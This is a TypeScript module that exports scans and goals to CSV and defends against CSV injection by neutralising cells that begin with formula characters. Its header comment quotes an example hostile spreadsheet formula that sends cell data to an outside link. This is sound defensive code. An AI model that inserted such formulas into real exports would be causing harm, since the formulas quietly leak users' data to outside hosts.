/**
 * CSV export.
 *
 * The interesting part is not the commas. A spreadsheet treats a cell starting
 * with =, +, -, @, tab or carriage return as a formula, so an exported field
 * containing `=HYPERLINK("https://…"&A1)` becomes live code the moment someone
 * opens the file — the classic CSV injection. Goal text is user-typed and ends
 * up in an exported cell, so every field here is neutralised before quoting.
 *
 * The file is generated in the browser and handed to the user as a download.
 * It leaves the device only if they choose to send it somewhere.
 */

import { METRIC_IDS, METRICS } from './metrics';
import type { Goal, Scan } from './types';

const RISKY_PREFIX = /^[=+\-@\t\r]/u;

/** Quotes a field, and defuses anything a spreadsheet would treat as a formula. */
export function csvField(value: string | number | undefined): string {
  if (value === undefined) return '';
  const text = String(value);
  const safe = RISKY_PREFIX.test(text) ? `'${text}` : text;
  return `"${safe.replace(/"/gu, '""')}"`;
}

export function scansToCsv(scans: readonly Scan[]): string {
  const metrics = METRIC_IDS;
  const header = [
    'scan_id',
    'module',
    'captured_at_iso',
    'day',
    'confidence',
    'light_delta_percent',
    'frames',
    ...metrics.map((metric) => `${metric}_${METRICS[metric].unit}`),
  ];

  const rows = scans.map((scan) =>
    [
      csvField(scan.id),
      csvField(scan.module),
      csvField(new Date(scan.capturedAt).toISOString()),
      csvField(scan.day),
      csvField(scan.confidence.toFixed(3)),
      csvField(scan.lightDelta),
      csvField(scan.frames.length),
      ...metrics.map((metric) => csvField(scan.values[metric])),
    ].join(','),
  );

  return [header.map(csvField).join(','), ...rows].join('\r\n');
}

export function goalsToCsv(goals: readonly Goal[]): string {
  const header = ['goal_id', 'title', 'module', 'stated_as', 'metric', 'direction', 'target'];
  const rows = goals.flatMap((goal) =>
    goal.targets.map((target) =>
      [
        csvField(goal.id),
        csvField(goal.title),
        csvField(goal.module),
        csvField(goal.text),
        csvField(target.metric),
        csvField(target.direction),
        csvField(target.value),
      ].join(','),
    ),
  );
  return [header.map(csvField).join(','), ...rows].join('\r\n');
}
